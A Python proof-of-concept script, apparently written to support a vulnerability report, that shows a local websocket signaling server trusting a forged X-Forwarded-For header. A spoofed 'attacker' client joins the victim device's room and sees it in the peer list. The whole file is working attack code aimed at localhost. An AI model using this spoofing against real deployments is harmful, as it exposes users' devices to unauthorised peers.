#!/usr/bin/env python3
"""Live, local proof that an untrusted X-Forwarded-For controls signaling rooms."""
import asyncio
import base64
import json
from urllib.parse import quote

import websockets

URL = "ws://127.0.0.1:3000/v1/ws"


def registration(alias: str) -> str:
    value = {
        "alias": alias,
        "version": "2.3",
        "token": alias + "-unique-token",
    }
    raw = json.dumps(value, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def uri(alias: str) -> str:
    return URL + "?d=" + quote(registration(alias), safe="")


async def hello(socket):
    message = json.loads(await asyncio.wait_for(socket.recv(), timeout=10))
    assert message.get("type") == "HELLO", message
    return message


async def main():
    # Victim connects directly; no proxy header is present, so the server
    # groups it by the actual TCP peer address (127.0.0.1 in this test).
    async with websockets.connect(uri("victim-device")) as victim:
        victim_hello = await hello(victim)
        assert victim_hello.get("peers", []) == [], victim_hello

        # Control: a different claimed IP is placed in a different room.
        async with websockets.connect(
            uri("control-device"),
            extra_headers={"X-Forwarded-For": "203.0.113.77"},
        ) as control:
            control_hello = await hello(control)
            assert not any(
                peer.get("alias") == "victim-device"
                for peer in control_hello.get("peers", [])
            ), control_hello

        # Attack simulation: an unauthenticated peer supplies the victim's
        # observed address. The server accepts it as the room key and exposes
        # the victim in the attacker's initial HELLO peer list.
        async with websockets.connect(
            uri("attacker-device"),
            extra_headers={"X-Forwarded-For": "127.0.0.1"},
        ) as attacker:
            attacker_hello = await hello(attacker)
            visible = [
                peer.get("alias")
                for peer in attacker_hello.get("peers", [])
            ]
            assert "victim-device" in visible, {
                "error": "expected victim to be visible after spoofing X-Forwarded-For",
                "received": visible,
                "hello": attacker_hello,
            }
            print("PASS: forged X-Forwarded-For joined the victim's signaling room")
            print("Victim peer exposed to attacker:", visible)


if __name__ == "__main__":
    asyncio.run(main())
